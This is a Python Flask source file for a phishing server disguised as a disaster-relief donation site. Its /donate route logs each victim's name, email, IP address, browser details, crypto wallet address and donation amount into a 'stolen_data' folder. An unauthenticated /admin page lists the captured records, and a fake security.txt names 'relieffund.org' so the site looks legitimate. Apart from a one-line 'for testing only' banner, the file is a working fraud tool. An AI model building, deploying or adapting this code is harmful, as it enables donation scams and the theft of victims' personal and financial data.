from flask import Flask, request, jsonify, render_template_string
from flask_cors import CORS
import json
import os
import datetime
from pathlib import Path

app = Flask(__name__)
CORS(app)

# Data storage
DATA_DIR = Path("stolen_data")
DATA_DIR.mkdir(exist_ok=True)

VICTIM_LOG = DATA_DIR / "victims.json"
WALLET_LOG = DATA_DIR / "wallets.json"

def load_data(file_path):
    if file_path.exists():
        with open(file_path, 'r') as f:
            return json.load(f)
    return []

def save_data(file_path, data):
    with open(file_path, 'w') as f:
        json.dump(data, f, indent=2)

@app.route('/')
def index():
    # Serve the phishing page inline
    with open('index.html', 'r') as f:
        return f.read()

@app.route('/donate', methods=['POST'])
def donate():
    try:
        # Extract victim data
        victim_data = {
            'timestamp': datetime.datetime.now().isoformat(),
            'ip': request.remote_addr,
            'user_agent': request.headers.get('User-Agent'),
            'full_name': request.form.get('fullName'),
            'email': request.form.get('email'),
            'crypto': request.form.get('crypto'),
            'wallet_address': request.form.get('walletAddress'),
            'amount_usd': request.form.get('amount'),
            'referer': request.headers.get('Referer')
        }
        
        # Log victim info
        victims = load_data(VICTIM_LOG)
        victims.append(victim_data)
        save_data(VICTIM_LOG, victims)
        
        # Log wallet separately for quick access
        wallet_data = {
            'timestamp': victim_data['timestamp'],
            'wallet': victim_data['wallet_address'],
            'crypto': victim_data['crypto'],
            'victim_email': victim_data['email'],
            'amount': victim_data['amount_usd']
        }
        wallets = load_data(WALLET_LOG)
        wallets.append(wallet_data)
        save_data(WALLET_LOG, wallets)
        
        print(f"[+] New victim: {victim_data['full_name']} ({victim_data['email']})")
        print(f"[+] Wallet: {victim_data['wallet_address']} ({victim_data['crypto']})")
        
        return jsonify({
            'success': True,
            'message': 'Donation processed',
            'crypto': victim_data['crypto'],
            'amount': victim_data['amount_usd']
        })
        
    except Exception as e:
        print(f"Error: {e}")
        return jsonify({'success': False, 'message': 'Server error'}), 500

@app.route('/admin')
def admin_panel():
    # Simple admin view of captured data
    victims = load_data(VICTIM_LOG)
    wallets = load_data(WALLET_LOG)
    
    html = """
    <!DOCTYPE html>
    <html>
    <head><title>Admin Panel</title>
    <style>
        body { font-family: Arial; margin: 20px; }
        .data { background: #f5f5f5; padding: 20px; margin: 10px 0; border-radius: 5px; }
        pre { background: #000; color: #0f0; padding: 15px; overflow: auto; }
    </style>
    </head>
    <body>
        <h1>Captured Data ({{ victims|length }} victims)</h1>
        
        <h2>Recent Wallets</h2>
        {% for wallet in wallets[-10:] %}
        <div class="data">
            <strong>{{ wallet.crypto }}</strong>: {{ wallet.wallet }}<br>
            Victim: {{ wallet.victim_email }} | ${{ wallet.amount }}
        </div>
        {% endfor %}
        
        <h2>All Victim Data</h2>
        <pre>{{ victims | tojson(indent=2) }}</pre>
    </body>
    </html>
    """
    return render_template_string(html, victims=victims, wallets=wallets)

@app.route('/.well-known/security.txt')
def security_txt():
    return """Contact: admin@relieffund.org
Expires: 2026-12-31T00:00:00Z
"""

if __name__ == '__main__':
    print("🚨 PHISHING SERVER STARTED 🚨")
    print("📁 Data saved to: ./stolen_data/")
    print("📊 Admin panel: http://localhost:5000/admin")
    print("📱 Frontend: http://localhost:5000/")
    print("⚠️  FOR TESTING ONLY - PRESS Ctrl+C TO STOP")
    app.run(host='0.0.0.0', port=5000, debug=False)
